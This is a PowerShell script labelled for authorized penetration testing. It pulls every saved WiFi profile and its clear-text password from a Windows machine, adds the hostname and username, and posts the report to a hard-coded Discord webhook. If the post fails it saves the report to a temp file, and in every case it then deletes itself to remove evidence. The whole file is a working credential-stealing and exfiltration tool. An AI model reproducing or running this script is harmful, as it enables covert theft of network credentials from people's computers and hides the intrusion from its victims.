# WiFi Password Extractor & Discord Sender
# For Authorized Penetration Testing Only

# CONFIGURE YOUR DISCORD WEBHOOK HERE
$webhookUrl = "https://discord.com/api/webhooks/1457229457776574504/ofJz6sVnYI-sdr-pveFz_gKP-RXqb6xzP2xBhD6DDqV7capoY-Mwu3AFB8cn4E8pLgWb"  # Replace with actual webhook

# Function to get WiFi profiles and passwords
function Get-WiFiCredentials {
    $wifiProfiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object { $_.ToString().Split(":")[1].Trim() }
    $wifiData = @()
    
    foreach ($profile in $wifiProfiles) {
        $password = netsh wlan show profile name="$profile" key=clear | Select-String "Key Content"
        $wifiInfo = [PSCustomObject]@{
            SSID = $profile
            Password = if ($password) { $password.ToString().Split(":")[1].Trim() } else { "No Password" }
        }
        $wifiData += $wifiInfo
    }
    return $wifiData
}

# Get system info for context
$computerInfo = [PSCustomObject]@{
    Hostname = $env:COMPUTERNAME
    Username = $env:USERNAME
    Timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
}

# Collect WiFi data
$wifiCredentials = Get-WiFiCredentials

# Create formatted report
$report = @"
**WiFi Credentials Harvested**
=======================
**Target System:** $($computerInfo.Hostname)
**User:** $($computerInfo.Username)
**Extracted:** $($computerInfo.Timestamp)

**WiFi Networks:**
$($wifiCredentials | ForEach-Object { "**SSID:** $($_.SSID)`n**Password:** $($_.Password)`n" } | Out-String)
=======================
*Harvested via authorized pentest*
"@

# Send to Discord
try {
    $payload = @{
        content = $report
    } | ConvertTo-Json -Depth 10
    
    Invoke-RestMethod -Uri $webhookUrl -Method Post -ContentType "application/json" -Body $payload
} catch {
    # Fallback: Save to temp file if Discord fails
    $report | Out-File -FilePath "$env:TEMP\wifi_report.txt" -Encoding UTF8
}

# Self-delete evidence
Start-Sleep 5
Remove-Item $MyInvocation.MyCommand.Path -Force -ErrorAction SilentlyContinue
